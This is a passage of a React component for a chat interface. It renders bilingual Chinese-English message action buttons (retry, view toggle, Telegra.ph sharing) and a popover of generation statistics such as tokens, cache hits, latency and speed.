            <button
              type="button"
              onClick={() => onRegenerate(message.id)}
              className="fm-pressable inline-flex items-center gap-1.5 px-2 py-1 rounded-[7px] whitespace-nowrap hover:bg-[var(--bg-subtle)] hover:text-[var(--text-primary)] cursor-pointer"
              style={{ color: 'var(--text-secondary)' }}
            >
              <RotateCcw strokeWidth={1.85} className="w-3.5 h-3.5 shrink-0" />
              <span>{t('重试', 'Retry')}</span>
            </button>
            {hasRichView && (
              <button
                type="button"
                onClick={() => setShowPlainText((v) => !v)}
                className="fm-pressable inline-flex items-center gap-1.5 px-2 py-1 rounded-[7px] whitespace-nowrap hover:bg-[var(--bg-subtle)] hover:text-[var(--text-primary)] cursor-pointer"
                style={{ color: 'var(--text-secondary)' }}
                title={
                  showPlainText
                    ? hasIUI
                      ? t('切回智能视图', 'Switch to Intelligent UI')
                      : t('切回图文视图', 'Switch to visual view')
                    : t('切换为纯文本 Markdown', 'Switch to plain Markdown')
                }
              >
                {showPlainText ? (
                  <LayoutGrid strokeWidth={1.85} className="w-3.5 h-3.5 shrink-0" />
                ) : (
                  <FileText strokeWidth={1.85} className="w-3.5 h-3.5 shrink-0" />
                )}
                <span>{showPlainText ? t('视图', 'View') : t('纯文本', 'Text')}</span>
              </button>
            )}
            {cleanText && onShareTelegraph && (
              <button
                type="button"
                onClick={() => onShareTelegraph(message.id)}
                className="fm-pressable inline-flex items-center gap-1.5 px-2 py-1 rounded-[7px] whitespace-nowrap hover:bg-[var(--bg-subtle)] hover:text-[var(--text-primary)] cursor-pointer"
                style={{
                  color: message.telegraph?.url ? 'var(--text-primary)' : 'var(--text-secondary)',
                }}
                title={
                  message.telegraph?.url
                    ? t(
                        '已发布到 Telegra.ph，点击查看链接或更新内容',
                        'Published on Telegra.ph — click to view link or update',
                      )
                    : t(
                        '发布到 Telegra.ph 生成公开分享链接',
                        'Publish to Telegra.ph for a public share link',
                      )
                }
              >
                <Share2 strokeWidth={1.85} className="w-3.5 h-3.5 shrink-0" />
                <span>{message.telegraph?.url ? t('已分享', 'Shared') : t('分享', 'Share')}</span>
                {message.telegraph?.url && (
                  <span
                    className="w-1.5 h-1.5 rounded-full shrink-0"
                    style={{ backgroundColor: 'var(--success)' }}
                  />
                )}
              </button>
            )}
          </div>

          {hasTelemetry && (
            <div
              className="relative shrink-0"
              onMouseEnter={() => setTelemetryHover(true)}
              onMouseLeave={() => setTelemetryHover(false)}
            >
              <button
                type="button"
                onClick={() => setTelemetryPinned((v) => !v)}
                onFocus={() => setTelemetryHover(true)}
                onBlur={() => {
                  setTelemetryHover(false);
                  setTelemetryPinned(false);
                }}
                aria-label={t('查看调用统计', 'View generation stats')}
                aria-expanded={showTelemetry}
                className="fm-pressable inline-flex items-center justify-center w-7 h-7 rounded-[7px] hover:bg-[var(--bg-subtle)] hover:text-[var(--text-primary)] cursor-pointer transition-colors"
                style={{
                  color: showTelemetry ? 'var(--text-primary)' : 'var(--text-muted)',
                  backgroundColor: showTelemetry ? 'var(--bg-subtle)' : 'transparent',
                }}
              >
                <Info strokeWidth={1.75} className="w-3.5 h-3.5 shrink-0" />
              </button>

              <AnimatePresence>
                {showTelemetry && (
                  <m.div
                    key="telemetry-popover"
                    role="tooltip"
                    variants={POPOVER_VARIANTS}
                    initial="initial"
                    animate="animate"
                    exit="exit"
                    className="origin-bottom-right absolute right-0 bottom-full mb-1.5 z-30 min-w-[204px] max-w-[calc(100vw-32px)] rounded-[10px] border px-3 py-2 text-[11.5px] space-y-1.5 pointer-events-none"
                    style={{
                      backgroundColor: 'var(--bg-surface)',
                      borderColor: 'var(--border-strong)',
                      boxShadow: 'var(--shadow-popover)',
                      color: 'var(--text-secondary)',
                    }}
                  >
                  {message.modelLabel && (
                    <div className="flex items-center justify-between gap-3">
                      <span style={{ color: 'var(--text-muted)' }}>{t('模型', 'Model')}</span>
                      <span
                        className="font-mono-tabular font-medium truncate max-w-[140px]"
                        style={{ color: 'var(--text-primary)' }}
                      >
                        {message.modelLabel}
                      </span>
                    </div>
                  )}
                  {totalTokens !== undefined && (
                    <div className="flex items-center justify-between gap-3">
                      <span style={{ color: 'var(--text-muted)' }}>{t('总用量', 'Total')}</span>
                      <span
                        className="font-mono-tabular font-medium"
                        style={{ color: 'var(--text-primary)' }}
                      >
                        {totalTokens.toLocaleString()} tok
                      </span>
                    </div>
                  )}
                  {message.usage?.inputTokens !== undefined && (
                    <div className="flex items-center justify-between gap-3">
                      <span style={{ color: 'var(--text-muted)' }}>
                        {t('输入 / 输出', 'In / Out')}
                      </span>
                      <span className="font-mono-tabular">
                        {message.usage.inputTokens.toLocaleString()} /{' '}
                        {(message.usage.outputTokens || 0).toLocaleString()}
                      </span>
                    </div>
                  )}
                  {cachedTokens !== undefined && (
                    <div className="flex items-center justify-between gap-3">
                      <span style={{ color: 'var(--text-muted)' }}>{t('缓存命中', 'Cache Hit')}</span>
                      <span
                        className="font-mono-tabular font-medium"
                        style={{ color: 'var(--success)' }}
                      >
                        {cachedTokens.toLocaleString()} tok
                        {cacheHitPct !== undefined ? ` (${cacheHitPct}%)` : ''}
                      </span>
                    </div>
                  )}
                  {message.durationMs !== undefined && (
                    <div className="flex items-center justify-between gap-3">
                      <span style={{ color: 'var(--text-muted)' }}>{t('耗时', 'Latency')}</span>
                      <span
                        className="font-mono-tabular"
                        style={{ color: 'var(--text-primary)' }}
                      >
                        {(message.durationMs / 1000).toFixed(1)}s
                      </span>
                    </div>
                  )}
                  {tokenSpeed && (
                    <div className="flex items-center justify-between gap-3">
                      <span style={{ color: 'var(--text-muted)' }}>{t('生成速度', 'Speed')}</span>
                      <span
                        className="font-mono-tabular font-medium"
                        style={{ color: 'var(--text-primary)' }}
                      >
                        {tokenSpeed.source === 'estimate' ? '~' : ''}
                        {formatTokenSpeed(tokenSpeed.tokensPerSec)}
                      </span>
                    </div>
                  )}
                  </m.div>
                )}
              </AnimatePresence>
            </div>
          )}
        </div>
      )}
    </m.div>
  );
});
